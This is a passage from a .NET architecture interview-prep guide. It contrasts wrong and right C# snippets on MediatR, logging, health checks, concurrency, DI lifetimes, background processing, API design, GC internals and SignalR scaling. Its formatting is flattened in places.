**WHAT BREAKS WITHOUT IT: **Without factory, 15 lines copy-pasted 8 places. Add channel, miss 2. Unnoticed for months.


## **4. Mediator Pattern (MediatR)**

**CONCEPT: **Decouple senders from handlers. Pipeline behaviors for cross-cutting. NOT the same as CQRS.

**SCENARIO: ***Dev puts all logic in MediatR handlers, says 'we're doing CQRS.' What are they actually doing?*

**YOUR PROJECT: **HR Data Exposure Platform — Domain events

**WHY HERE: **In-process events via MediatR. Pipeline behaviors added validation/logging. This is NOT CQRS.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class GetOrderHandler
: IRequestHandler<GetOrderQ, Order> {
    public async Task<Order> Handle(
    GetOrderQ q, CancellationToken c)
    {
        return await _ctx.Orders
        .Include(o => o.Lines)
        .FirstAsync(o => o.Id == q.Id);
    }
    // Same DbContext, same model,
    // same Change Tracker as writes.
    // This is MediatR, not CQRS.
}
```

**✓ RIGHT**
```csharp
// WRITE: domain model public class PlaceOrderHandler
: IRequestHandler<PlaceOrderCmd> {
    private readonly IWriteDbCtx _wCtx;
}
// READ: thin projection public class GetOrderHandler
: IRequestHandler<GetOrderQ,
OrderView> {
    private readonly IReadDbCtx _rCtx;
    // Different DbContext config
    // AsNoTracking, denormalized
    // Different model entirely
}
```

**WHAT BREAKS WITHOUT IT: **Confusing MediatR with CQRS signals you don't understand either. Real CQRS has different read/write models.


# **OBSERVABILITY & DIAGNOSTICS**

## **1. Structured Logging with Correlation IDs**

**CONCEPT: **Log key-value pairs, not strings. Correlation ID flows through all service calls. Links logs across services for single request.

**SCENARIO: ***User reports 500. Logs show 50K entries for that hour. How find relevant ones?*

**YOUR PROJECT: **Post Result Dashboard — Application Insights

**WHY HERE: **50K concurrent: unstructured logs are unsearchable. App Insights with structured logging: query by user, status, correlation ID.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
_logger.LogError(
"Error processing order " +
orderId + " for user " + userId +
" at " + DateTime.Now); // 50K entries. Find ONE user's // request across API, Redis, // SQL, Bus? grep? Good luck.
```

**✓ RIGHT**
```csharp
using (_logger.BeginScope(
new Dictionary<string, object> {
    ["CorrelationId"] = correlationId,
    ["UserId"] = userId })) {
    _logger.LogError(
    "Order {OrderId} failed: {Error}",
    orderId, ex.Message);
}
// App Insights query: // traces | where customDimensions //
.CorrelationId == "abc-123" // All logs for one request.
```

**WHAT BREAKS WITHOUT IT: **Without correlation IDs, request touching API → Redis → SQL → Bus = 5 unlinked entries. Timestamp grep doesn't work under concurrency.


## **2. Health Checks: Readiness vs Liveness**

**CONCEPT: **Liveness: process alive? Readiness: can serve traffic? Separate concerns, separate timeouts. DB-dependent health = restart loop risk.

**SCENARIO: ***Health check calls DB. DB timeout 30s. Probe interval 10s. Azure restarts. More failures. Restart loop. Fix?*

**YOUR PROJECT: **Post Result Dashboard — App Service auto-scaling

**WHY HERE: **Auto-scaling depends on health check. Timeout must be shorter than probe interval.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
services.AddHealthChecks()
.AddSqlServer(
connectionString,
timeout:
TimeSpan.FromSeconds(30)); // DB slow? Check = 30s. // Probe interval = 10s. // Azure: no response in 10s. // Restart. DB still slow. // Restart loop.
```

**✓ RIGHT**
```csharp
services.AddHealthChecks()
.AddCheck("self",
() => HealthCheckResult.Healthy(),
tags: new[] { "live" })
.AddSqlServer(connectionString,
timeout: TimeSpan.FromSeconds(3),
tags: new[] { "ready" }); app.MapHealthChecks("/health/live",
new() { Predicate = r =>
    r.Tags.Contains("live") }); app.MapHealthChecks("/health/ready",
new() { Predicate = r =>
    r.Tags.Contains("ready") });
```

**WHAT BREAKS WITHOUT IT: **Health checks testing every dependency = hostage to slowest. Redis 5s = health check 5s = LB thinks unhealthy.


# **CONCURRENCY & THREAD SAFETY**

## **1. Optimistic Concurrency (RowVersion)**

**CONCEPT: **Multiple users read same data. On write, check if changed via version token. If changed, DbUpdateConcurrencyException. No locks during read-think-write.

**SCENARIO: ***Two admins edit same record. A saves. B saves later, overwriting. How does RowVersion prevent this?*

**YOUR PROJECT: **Post Result Dashboard — Multi-user editing

**WHY HERE: **Multiple center admins updating comparison data. Without concurrency check, last save wins silently.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public async Task Update(
ExamResult result) {
    var entity = await _ctx
    .ExamResults.FindAsync(result.Id);
    entity.Score = result.Score;
    entity.Grade = result.Grade;
    await _ctx.SaveChangesAsync();
    // Admin A's changes?
    // Silently overwritten.
    // No error. No warning.
}
```

**✓ RIGHT**
```csharp
public class ExamResult {
    [Timestamp]
    public byte[] RowVersion { get; set;
    }
}
public async Task Update(...) {
    try {
        _ctx.Entry(entity)
        .OriginalValues["RowVersion"]
        = result.RowVersion;
        await _ctx.SaveChangesAsync();
    } catch (
    DbUpdateConcurrencyException) {
        // Show conflict resolution UI
    }
}
```

**WHAT BREAKS WITHOUT IT: **Lost update: A fixes attendance, B fixes grades 5s later. B's save overwrites A's fix. Silently wrong.


## **2. Distributed Locking (Redis)**

**CONCEPT: **Coordinate exclusive access across instances. Redis SETNX with TTL. Lock MUST have TTL — crashed process without TTL holds lock forever.

**SCENARIO: ***3 App Service instances poll outbox simultaneously. Each publishes same message 3 times. Fix?*

**YOUR PROJECT: **Post Result Dashboard + HR Data Exposure Platform — Background processing at scale

**WHY HERE: **Auto-scaling = background jobs on every instance. Redis lock ensures only one instance polls.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class OutboxPoller
: BackgroundService {
    protected override async Task
    ExecuteAsync(CancellationToken ct)
    {
        while (!ct.IsCancellationRequested)
        {
            var msgs = await _repo
            .GetUnpublished();
            foreach (var m in msgs)
            await _bus.Publish(m);
            // 3 instances = 3x messages
        }
    }
}
```

**✓ RIGHT**
```csharp
protected override async Task
ExecuteAsync(CancellationToken ct) {
    while (!ct.IsCancellationRequested)
    {
        await using var lck = await
        _redisLock.AcquireAsync(
        "outbox-poller",
        expiry: TimeSpan.FromMinutes(2),
        wait: TimeSpan.FromSeconds(5));
        if (lck == null) continue;
        // Only ONE instance runs this
        var msgs = await _repo
        .GetUnpublished();
        foreach (var m in msgs)
        await _bus.Publish(m);
    }
}
```

**WHAT BREAKS WITHOUT IT: **No lock: duplicate publishing. Lock no TTL: crash = lock forever. TTL too short: expires mid-processing, duplicates again.


## **3. ConfigureAwait(false)**

**CONCEPT: **Don't capture SynchronizationContext. ASP.NET Core: unnecessary. Library code: prevents deadlocks when called from UI frameworks.

**SCENARIO: ***Dev adds ConfigureAwait(false) in ASP.NET Core controllers. Another adds it to shared NuGet library. Who is right?*

**YOUR PROJECT: **Post Result Dashboard — Shared library code

**WHY HERE: **Shared libraries used across contexts. ConfigureAwait(false) prevents deadlocks when someone calls .Result in WPF/Blazor.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// ASP.NET Core controller — noise public async Task<IActionResult> Get() {
    var data = await _service
    .GetDataAsync()
    .ConfigureAwait(false);
    // Unnecessary. No SyncContext
    // in ASP.NET Core.
    // Just noise in controllers.
    return Ok(data);
}
```

**✓ RIGHT**
```csharp
// Shared NuGet library — essential public async Task<Data> GetDataAsync() {
    var raw = await _http
    .GetAsync(url)
    .ConfigureAwait(false);
    // Essential: may be called from
    // WPF, Blazor Server, old ASP.NET
    // (all have SyncContext).
    // Without: .Result = deadlock.
    return Parse(raw);
}
```

**WHAT BREAKS WITHOUT IT: **Without it in library: WPF calls .Result. Await tries to resume on UI thread. UI blocked. Deadlock.


## **4. ValueTask<T>**

**CONCEPT: **Struct wrapping sync result (no alloc) or IValueTaskSource (poolable). Await exactly ONCE. Use when hot path completes synchronously.

**SCENARIO: ***Junior replaced all Task<T> with ValueTask<T>. Allocations dropped. Danger introduced?*

**YOUR PROJECT: **Post Result Dashboard — High-performance reads

**WHY HERE: **Cache hits return synchronously. ValueTask avoids Task allocation on hot path. Write paths stay Task<T>.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var vt1 = GetDataAsync(1); var vt2 = GetDataAsync(2);
// UNSAFE: ValueTask awaited // multiple times via WhenAll await Task.WhenAll(
vt1.AsTask(), vt2.AsTask()); // IValueTaskSource may recycle // between AsTask() and await. // Intermittent prod failures.
```

**✓ RIGHT**
```csharp
public ValueTask<Data> GetAsync(
int id) {
    if (_cache.TryGet(id, out var d))
    return new ValueTask<Data>(d);
    // Hot path: no allocation!
    return new ValueTask<Data>(
    LoadFromDbAsync(id));
    // Cold path: wraps Task
}
// Caller: await exactly once var data = await GetAsync(id); // Never store. Never WhenAll.
```

**WHAT BREAKS WITHOUT IT: **Double-await: undefined behavior. Task.WhenAll(vt1, vt2) unsafe. Compiles, passes tests, fails intermittently in prod.


# **MIGRATION & MODERNIZATION**

## **1. Strangler Fig Pattern**

**CONCEPT: **Incrementally replace legacy via routing facade. New features on new system. Old stays until migrated. No big-bang rewrite.

**SCENARIO: ***Legacy .NET 4.6 monolith, 200 endpoints. Management wants .NET 8 in 6 months. Dev proposes rewrite. Counter?*

**YOUR PROJECT: **iPaaS SOAP-to-REST + API Governance Platform

**WHY HERE: **SOAP-to-REST via APIM IS the Strangler Fig. APIM = facade. New consumers call REST, old call SOAP. Over time, SOAP decommissioned.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// Big-bang rewrite plan // Month 1-6: rewrite 200 endpoints // Month 6: flip the switch // Reality: //
Month 3: legacy gets 5 patches //
Month 5: rewrite 60% done //
Month 6: demo missing features //
Month 8: still not done
```

**✓ RIGHT**
```csharp
// Strangler Fig via APIM // Week 1: APIM routes all to legacy // Week 2: /api/orders → new .NET 8 // Week 4: /api/inventory migrated // Legacy endpoints still work. // New features on .NET 8 only. // Old system shrinks over time. // APIM policy routes by path.
```

**WHAT BREAKS WITHOUT IT: **Full rewrite = 6 months zero features, massive regression. Strangler Fig: endpoint 1 on .NET 8 in week 2.


## **2. Branch by Abstraction**

**CONCEPT: **Interface over component being replaced. Old and new behind same interface. Switch via DI or feature flag.

**SCENARIO: ***Replacing legacy notification system. 15 services depend on it. How without flag day?*

**YOUR PROJECT: **HR Data Exposure Platform — ETL source migration

**WHY HERE: **Both old and new pipeline behind IHRDataSource. Feature flags control which. New fails? Flip flag.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class ApprovalService {
    private readonly LegacyNotifier
    _notifier;
    public void Notify(Request r) {
        _notifier.SendLegacyEmail(r);
        // 15 services do this.
        // Replace? Change all 15.
        // Test all 15. Deploy all.
    }
}
```

**✓ RIGHT**
```csharp
public interface INotifier {
    Task NotifyAsync(Request r);
}
public class LegacyAdapter
: INotifier { ... }
public class ModernNotifier
: INotifier { ... }
// DI switch: if (flags.UseModern)
services.AddScoped
<INotifier, ModernNotifier>(); else
services.AddScoped
<INotifier, LegacyAdapter>(); // Rollback = flip flag.
```

**WHAT BREAKS WITHOUT IT: **Without abstraction: replace means changing 15 files. Bug? Roll back 15 changes. With abstraction: one DI change.


## **3. Blue-Green / Canary Deployment**

**CONCEPT: **Blue-Green: deploy to idle env, switch traffic. Canary: small % to new. Azure App Service deployment slots.

**SCENARIO: ***Deploy to staging slot, swap to prod. 5 min later, errors. Rollback process? Data lost during swap?*

**YOUR PROJECT: **Post Result Dashboard — Azure App Service

**WHY HERE: **Deployment slots: staging → warm up → swap. Key: slot settings don't swap.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
// appsettings.json {
    "ConnectionStrings": {
        "SqlDb": "Server=prod-sql..."
        // NOT marked as slot setting!
    }
}
// Swap: prod uses staging DB. // Users write to staging DB. // Swap back. Orders? Gone.
```

**✓ RIGHT**
```csharp
// Azure Portal: SqlDb marked as // "Deployment slot setting" ✓ // // Swap behavior: //
Prod slot keeps prod DB //
Staging slot keeps staging DB //
Only CODE swaps. // Rollback: swap back. Instant. // No data loss. // Users never hit wrong DB.
```

**WHAT BREAKS WITHOUT IT: **Unmarked slot settings = production points to staging DB. Users write there. Swap back = those writes lost.


# **DI LIFECYCLE MANAGEMENT**

## **1. Transient vs Scoped vs Singleton**

**CONCEPT: **Transient: new every injection. Scoped: one per HTTP request. Singleton: one for app. Choice = state sharing + thread safety.

**SCENARIO: ***Dev registers DbContext as Singleton 'for performance.' Works in dev. Two requests share it in prod. What happens?*

**YOUR PROJECT: **Post Result Dashboard + HR Data Exposure Platform

**WHY HERE: **DbContext is Scoped: not thread-safe. Each request gets own instance. Singleton = Change Tracker leaks across requests.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
services.AddSingleton<AppDbContext>(); // Request A loads Order #1 // Request B loads Order #2 // Same Change Tracker! // Request A SaveChanges: //
saves Order #1 AND #2 //
including B's half-done edits. // Data corruption. // Works in dev (one user). // Breaks in prod (concurrent).
```

**✓ RIGHT**
```csharp
services.AddDbContext<AppDbContext>(
o => o.UseSqlServer(connStr),
ServiceLifetime.Scoped); // Each HTTP request: //
own DbContext instance //
own Change Tracker //
own transaction scope //
disposed at request end // Thread-safe by isolation.
```

**WHAT BREAKS WITHOUT IT: **Request A's tracked entities in B's SaveChanges. Data corruption. Only surfaces under concurrent load.


## **2. Captive Dependency Anti-Pattern**

**CONCEPT: **Singleton depends on Scoped service. Scoped resolved once, held forever. DbContext disposed but still referenced.

**SCENARIO: ***Singleton cache takes IOrderRepo (Scoped). Works first request. Second: ObjectDisposedException. Why?*

**YOUR PROJECT: **Post Result Dashboard — DI architecture

**WHY HERE: **IHostedService (Singleton) depending on Scoped repo = DbContext dies after first scope.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class CacheService // Singleton {
    private readonly IOrderRepo _repo;
    // ^ Scoped, held by Singleton
    public CacheService(IOrderRepo r)
    {
        _repo = r;
        // Repo's DbContext created once.
        // After first scope ends,
        // DbContext disposed.
        // Second call:
        // ObjectDisposedException
    }
}
```

**✓ RIGHT**
```csharp
public class CacheService // Singleton {
    private readonly IServiceScopeFactory
    _sf;
    public async Task<Order> GetAsync(
    int id)
    {
        using var scope = _sf.CreateScope();
        var repo = scope.ServiceProvider
        .GetRequiredService<IOrderRepo>();
        // Fresh scope, fresh DbContext.
        return await repo.GetAsync(id);
    }
}
```

**WHAT BREAKS WITHOUT IT: **Fix is NOT making repo Singleton. Fix: IServiceScopeFactory, new scope per operation.


## **3. Keyed / Named Services (.NET 8)**

**CONCEPT: **Multiple implementations, same interface, distinguished by key. [FromKeyedServices] in .NET 8.

**SCENARIO: ***INotifSender with Email, Slack, Teams. Dev injects EmailSender directly. Why does this break architecture?*

**YOUR PROJECT: **HR Data Exposure Platform — Multi-channel notifications

**WHY HERE: **Different approval stages needed different channels. Keyed services: interface + key selects implementation.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class ApprovalController {
    private readonly EmailSender _email;
    // Coupled to concrete type.
    // Replace with SendGrid?
    //
    Change constructor.
    // Test with fake?
    //
    Change constructor. }
```

**✓ RIGHT**
```csharp
services.AddKeyedScoped
<INotifSender,EmailSender>("email"); services.AddKeyedScoped
<INotifSender,SlackSender>("slack");
public class ApprovalController {
    public ApprovalController(
    [FromKeyedServices("email")]
    INotifSender sender) { }
    // Interface. Key selects impl.
    // Test: register FakeSender
    //
    under "email" key. }
```

**WHAT BREAKS WITHOUT IT: **Concrete injection bypasses DI testability. Can't substitute fake without changing constructor.


# **BACKGROUND PROCESSING**

## **1. IHostedService Silent Failure**

**CONCEPT: **BackgroundService crash does NOT crash web host by default. Silent failure: system appears healthy but background work stopped.

**SCENARIO: ***BackgroundService throws. API keeps serving. Events stop flowing. No alerts. What went wrong?*

**YOUR PROJECT: **HR Data Exposure Platform + Post Result Dashboard

**WHY HERE: **Before .NET 6, unhandled exception in ExecuteAsync silently swallowed. Setting StopHost makes crash visible.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public class OutboxPoller
: BackgroundService {
    protected override async Task
    ExecuteAsync(CancellationToken ct)
    {
        while (!ct.IsCancellationRequested)
        {
            var msgs = await _repo
            .GetUnpublished();
            foreach (var m in msgs)
            await _bus.Publish(m);
            // Unhandled exception?
            // Service dies silently.
            // API still healthy.
            // No one knows.
        }
    }
}
```

**✓ RIGHT**
```csharp
services.Configure<HostOptions>(o =>
o.BackgroundServiceExceptionBehavior
= BackgroundServiceExceptionBehavior
.StopHost);
protected override async Task
ExecuteAsync(CancellationToken ct) {
    while (!ct.IsCancellationRequested)
    {
        try {
            await PollAndPublish();
        } catch (Exception ex) {
            _logger.LogCritical(ex, "...");
            _health.SetDegraded();
            await Task.Delay(30_000, ct);
        }
    }
}
```

**WHAT BREAKS WITHOUT IT: **Most dangerous mode: system looks healthy but outbox messages pile up, events never reach consumers. Hours unnoticed.


## **2. Queue-Based Load Leveling**

**CONCEPT: **Queue between API and processor. API enqueues fast, returns 202. Processor dequeues at own pace. Absorbs spikes.

**SCENARIO: ***Report generation 30s. 1000 requests in 10s. Without queue, thread pool?*

**YOUR PROJECT: **Post Result Dashboard — Background report generation

**WHY HERE: **API writes to queue, returns 202 with polling URL. Workers process at controlled rate. Thread pool free.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[HttpPost("reports")] public async Task<IActionResult>
Generate(ReportRequest req) {
    var report = await _service
    .GenerateReport(req);
    // Blocks thread 30 seconds.
    // 100 concurrent = threads gone.
    // Dashboard dead.
    return File(report, "app/pdf");
}
```

**✓ RIGHT**
```csharp
[HttpPost("reports")] public async Task<IActionResult>
Generate(ReportRequest req) {
    var jobId = Guid.NewGuid();
    await _queue.EnqueueAsync(
    new ReportJob(jobId, req));
    return Accepted(
    $"/reports/{jobId}/status");
}
// Returns immediately. // Queue absorbs 1000 requests. // Workers process at own pace.
```

**WHAT BREAKS WITHOUT IT: **Without queue: 1000 × 30s = 30K thread-seconds. Pool has ~100 threads. All blocked. Dashboard GETs queue behind reports.


## **3. Competing Consumers**

**CONCEPT: **Multiple consumers read from same queue. Each message to one consumer. Service Bus sessions ensure ordered processing per entity.

**SCENARIO: ***3 consumers. Two events for same approval out of order. Consumer A processes second before B finishes first. Fix?*

**YOUR PROJECT: **HR Data Exposure Platform — Service Bus consumers

**WHY HERE: **Multiple instances consuming. Sessions ensure all messages for same approval go to same consumer.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var processor = client
.CreateProcessor("approvals"); processor.ProcessMessageAsync +=
async (args) => {
    var evt = Deserialize(
    args.Message);
    await Handle(evt);
    // Instance A: AllCompleted
    // Instance B: StepApproved
    // A first: access granted
    // Audit trail: incomplete
};
```

**✓ RIGHT**
```csharp
var processor = client
.CreateSessionProcessor(
"approvals"); // SessionId = ApprovalRequestId processor.ProcessMessageAsync +=
async (args) => {
    // All messages for Request=123
    // go to SAME consumer instance.
    // Processed in order:
    //
    1. StepApproved
    //
    2. AllCompleted
    // Audit trail: complete.
    await Handle(
    Deserialize(args.Message));
};
```

**WHAT BREAKS WITHOUT IT: **Without sessions: 'AllCompleted' grants access before 'StepApproved' updates trail. Incomplete audit.


# **API DESIGN PATTERNS**

## **1. API Versioning**

**CONCEPT: **URL path (/v1/), query string, or header. URL simplest. Breaking changes need new version; additive don't.

**SCENARIO: ***50 consumers. Rename 'userName' to 'fullName.' 20 can migrate now, 30 need 6 months. How?*

**YOUR PROJECT: **API Governance Platform — 200+ APIs

**WHY HERE: **URL path versioning via APIM. Old on v1, new on v2. APIM transformation maps v1 fields internally.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[HttpGet("users/{id}")] public UserDto Get(int id) =>
new() { FullName = user.Name }; // Renamed from userName. // 30 consumers expect userName. // All break on Monday.
```

**✓ RIGHT**
```csharp
[ApiVersion("1.0")] [Route("v{v:apiVersion}/users")] public class UsersV1 {
    [HttpGet("{id}")]
    public UserV1Dto Get(int id)
    => new() { UserName = user.Name };
} [ApiVersion("2.0")] [Route("v{v:apiVersion}/users")] public class UsersV2 {
    [HttpGet("{id}")]
    public UserV2Dto Get(int id)
    => new() { FullName = user.Name };
}
// Both live. Migrate slowly.
```

**WHAT BREAKS WITHOUT IT: **Without versioning, rename breaks all 50 simultaneously. 30 don't update. Monday: 30 broken integrations.


## **2. Cursor-Based Pagination**

**CONCEPT: **Offset: skip N, take M — breaks with inserts. Cursor: start after specific item — stable under writes.

**SCENARIO: ***Offset pagination. 100 inserts while user paginates. Sees duplicates, misses records. Why?*

**YOUR PROJECT: **HR Data Exposure Platform — OData with 15K vendors

**WHY HERE: **15K vendors querying while ETL inserts. Cursor provides stable window.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[HttpGet("employees")] public async Task<IActionResult> Get(
int page = 1, int size = 20) {
    var data = await _ctx.Employees
    .OrderBy(e => e.Id)
    .Skip((page-1)*size)
    .Take(size).ToListAsync();
    // 100 inserts between pages?
    // Duplicates + missed records.
}
```

**✓ RIGHT**
```csharp
[HttpGet("employees")] public async Task<IActionResult> Get(
int? afterId = null, int size = 20) {
    var q = _ctx.Employees
    .OrderBy(e => e.Id);
    if (afterId.HasValue)
    q = q.Where(e => e.Id > afterId);
    var data = await q.Take(size)
    .ToListAsync();
    return Ok(new { data,
        nextCursor = data.Last()?.Id });
    // Inserts don't shift window.
}
```

**WHAT BREAKS WITHOUT IT: **Offset + inserts = phantom reads and missed records. In HR, missing employees from compliance query = audit failure.


## **3. Idempotency Keys for POST**

**CONCEPT: **Client sends unique key. Server stores key + response. Same key = return stored response. Prevents duplicates.

**SCENARIO: ***User clicks 'Submit' twice. Two orders. Charged twice. Fix?*

**YOUR PROJECT: **HR Data Exposure Platform — Approval submission

**WHY HERE: **Approval requests duplicated on slow network. Idempotency key in Redis detects duplicates.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[HttpPost("orders")] public async Task<IActionResult>
Place(OrderDto dto) {
    var order = Order.Create(dto);
    await _repo.SaveAsync(order);
    await _payment.ChargeAsync(order);
    return Created(...);
    // User clicks twice?
    // Two orders. Two charges.
}
```

**✓ RIGHT**
```csharp
[HttpPost("orders")] public async Task<IActionResult>
Place(OrderDto dto,
[FromHeader(Name="Idempotency-Key")]
string key) {
    var existing = await _cache
    .GetAsync<OrderResult>(key);
    if (existing != null)
    return Ok(existing);
    var order = Order.Create(dto);
    await _repo.SaveAsync(order);
    await _cache.SetAsync(key, order,
    TimeSpan.FromHours(24));
    return Created(...);
}
```

**WHAT BREAKS WITHOUT IT: **Without: every retry creates new record. TTL too short: retry after expiry goes through. Too long: Redis grows.


## **4. ETag for Conditional Requests**

**CONCEPT: **Server returns ETag. Client sends If-None-Match. Unchanged = 304 (no body). Saves bandwidth and serialization.

**SCENARIO: ***5000 users refresh every 30s. Data changes once/hour. Without ETags, bandwidth? With?*

**YOUR PROJECT: **Post Result Dashboard — 50K concurrent

**WHY HERE: **Dashboard data changed rarely but requested constantly. 5000 × 30s × 304 (~1KB) vs 5000 × 30s × 50KB.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
[HttpGet("results/{id}")] public async Task<IActionResult>
Get(int id) {
    var data = await _repo.GetAsync(id);
    return Ok(data);
    // 5000 × 30s × 50KB
    // = 8.3 GB/hour
    // Data changed ONCE this hour.
}
```

**✓ RIGHT**
```csharp
[HttpGet("results/{id}")] public async Task<IActionResult>
Get(int id) {
    var data = await _repo.GetAsync(id);
    var etag = $"\\"{data.Version}\\"";
    if (Request.Headers.IfNoneMatch
    .ToString() == etag)
    return StatusCode(304);
    Response.Headers.ETag = etag;
    return Ok(data);
}
// 5000 × 30s × 304 = 167 MB/hr // 98% bandwidth reduction.
```

**WHAT BREAKS WITHOUT IT: **ETag computation must be cheaper than serialization. Efficient: use DB version, not content hash.


# **.NET INTERNALS**

## **1. Span<T> and Memory<T>**

**CONCEPT: **Span: ref struct, stack-only, zero-copy slicing. Can't be in async, fields, closures. Memory: heap-safe sibling for async.

**SCENARIO: ***Dev uses Span<byte> in async method. Doesn't compile. Switches to byte[] substring. Performance cost?*

**YOUR PROJECT: **Post Result Dashboard — JSON parsing, high-concurrency

**WHY HERE: **System.Text.Json uses Span internally. Understanding Span explains why STJ is faster than Newtonsoft.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public string ParseName(
byte[] json, int start, int len) {
    var slice = new byte[len];
    Array.Copy(json, start, slice,
    0, len);
    return Encoding.UTF8
    .GetString(slice);
    // Allocates new array + copies.
    // 50K req × 10KB = 500MB garbage.
}
```

**✓ RIGHT**
```csharp
public string ParseName(
ReadOnlySpan<byte> json,
int start, int len) {
    var slice = json.Slice(start, len);
    return Encoding.UTF8
    .GetString(slice);
    // No allocation, no copy.
    // Near-zero GC.
}
// Async? Use Memory<byte> instead.
```

**WHAT BREAKS WITHOUT IT: **byte[] substring: O(n) allocation+copy. Span.Slice: O(1), zero alloc. At 50K × 10KB = 500MB garbage vs near-zero.


## **2. Closure Memory Leaks**

**CONCEPT: **Closure captures variables from enclosing scope. Long-lived closure prevents GC. Compiler captures ALL variables in same scope into one class.

**SCENARIO: ***You diagnosed a LINQ closure memory leak via memory dump in the Post Result Dashboard. Walk through how.*

**YOUR PROJECT: **Post Result Dashboard — Memory dump analysis (from resume)

**WHY HERE: **LINQ closure captured reference to large object. Delegate stored long-lived. Memory dump showed GC root chain.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
public void Register() {
    var largeList = LoadData(); // 50MB
    var config = LoadConfig();
    _eventBus.Subscribe(evt => {
        Process(evt, config);
    });
    // Lambda captures BOTH variables
    // (same scope = same closure).
    // largeList held forever.
    // 50MB never collected.
}
```

**✓ RIGHT**
```csharp
public void Register() {
    var config = LoadConfig();
    RegisterHandler(config);
}
private void RegisterHandler(
Config config) {
    _eventBus.Subscribe(evt => {
        Process(evt, config);
    });
    // Separate scope: only config
    // captured. largeList not in
    // this scope. GC can collect it.
}
```

**WHAT BREAKS WITHOUT IT: **Lambda using 'x' and another using 'y' in same method = both captured. Long-lived ref to either keeps both alive.


## **3. System.Text.Json vs Newtonsoft**

**CONCEPT: **STJ: allocation-free via Span. Source generators eliminate reflection. 2-5x faster. Newtonsoft: reflection, string alloc, memory buffer.

**SCENARIO: ***50KB at 50K req/s with Newtonsoft. High Gen2. Why does STJ source generators help? Migration breaks?*

**YOUR PROJECT: **Post Result Dashboard — API serialization

**WHY HERE: **Newtonsoft: UTF-16 strings, reflection. STJ: direct UTF-8 stream, source generators compile-time.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var json = JsonConvert
.SerializeObject(data); // 1. Reflection: find properties // 2. Allocate UTF-16 string // 3. Buffer entire response // 4. Convert to UTF-8 for HTTP // 50K × 50KB = heavy GC // Handles circular refs, // private setters, comments.
```

**✓ RIGHT**
```csharp
[JsonSerializable(typeof(ExamResult))] public partial class AppJsonCtx
: JsonSerializerContext { }
services.ConfigureHttpJsonOptions(
o => o.SerializerOptions
.TypeInfoResolver =
AppJsonCtx.Default); // No reflection at runtime. // Direct UTF-8 stream output. // 2-5x fewer allocations. // BUT: test ALL DTOs for compat.
```

**WHAT BREAKS WITHOUT IT: **Newtonsoft handles circular refs (STJ throws). Newtonsoft deserializes to private setters (STJ doesn't). Comments break STJ. Test every DTO.


## **4. GC Generations and LOH**

**CONCEPT: **Gen0: fast. Gen2: expensive, freezes threads. LOH: >=85KB, collected with Gen2, not compacted by default. ArrayPool avoids LOH.

**SCENARIO: ***API allocates 100KB arrays. Memory climbs. Gen0 low. What's happening?*

**YOUR PROJECT: **Post Result Dashboard — 50K concurrent

**WHY HERE: **100KB > 85KB = LOH. Collected only with Gen2 (expensive). Without ArrayPool, each request creates LOH object.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var buffer = new byte[102400]; // > 85KB = LOH allocation // LOH collected with Gen2 only // Gen2 = full GC = freeze threads // 50K req × 100KB: //
LOH fills fast //
Gen2 every few seconds //
P99 latency spikes
```

**✓ RIGHT**
```csharp
var buf = ArrayPool<byte>
.Shared.Rent(102400); try {
    Process(buf.AsSpan(0, 102400));
} finally {
    ArrayPool<byte>.Shared.Return(buf);
}
// Same buffer reused. // No LOH allocation. // No Gen2 pressure. // Stable P99 latency.
```

**WHAT BREAKS WITHOUT IT: **LOH not compacted: different-sized allocs = fragmentation. Memory grows despite 'enough' free space.


# **REAL-TIME COMMUNICATION**

## **1. SignalR Scaling with Backplane**

**CONCEPT: **Connections are per-server. Multiple instances = connections split. Backplane (Redis, Azure SignalR Service) forwards across instances.

**SCENARIO: ***5000 clients on 3 instances. Update on Instance 1. Only Instance 1 clients see it. Why? Fix?*

**YOUR PROJECT: **Post Result Dashboard + iCafe (SignalR in boilerplate)

**WHY HERE: **Connections in-memory per server. Redis backplane bridges instances.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
services.AddSignalR(); // Instance 1: 2000 connections // Instance 2: 1500 connections // Instance 3: 1500 connections // Update on Instance 1: //
Only 2000 notified. //
3000 see stale data. // No error. No log. Silent.
```

**✓ RIGHT**
```csharp
services.AddSignalR()
.AddStackExchangeRedis(
connectionString,
o => o.Configuration
.ChannelPrefix =
RedisChannel.Literal("app")); // Or: Azure SignalR Service // All 3 instances share messages. // All 5000 clients notified.
```

**WHAT BREAKS WITHOUT IT: **Without backplane, scaling breaks real-time silently. 2 of 3 users don't get updates. Undetectable in single-instance testing.


## **2. SSE vs WebSocket vs Long Polling**

**CONCEPT: **WebSocket: full-duplex. SSE: server→client only, simpler. Long Polling: highest latency. SignalR negotiates automatically.

**SCENARIO: ***Dashboard needs live updates (server→client). Dev picks WebSocket. Corporate proxy blocks it. What happened?*

**YOUR PROJECT: **Video Streaming Platform + Post Result Dashboard

**WHY HERE: **Transcoding progress: server→client only. SSE sufficient. SignalR's transport negotiation handles proxy automatically.

**CODE COMPARISON:**

**✗ WRONG**
```csharp
var ws = new WebSocket(
'wss://api.example.com/live'); ws.onmessage = (e) =>
update(e.data); // Corporate proxy blocks WS. // Connection fails silently. // No updates. Stale dashboard.
```

**✓ RIGHT**
```csharp
const conn = new signalR
.HubConnectionBuilder()
.withUrl('/live', {
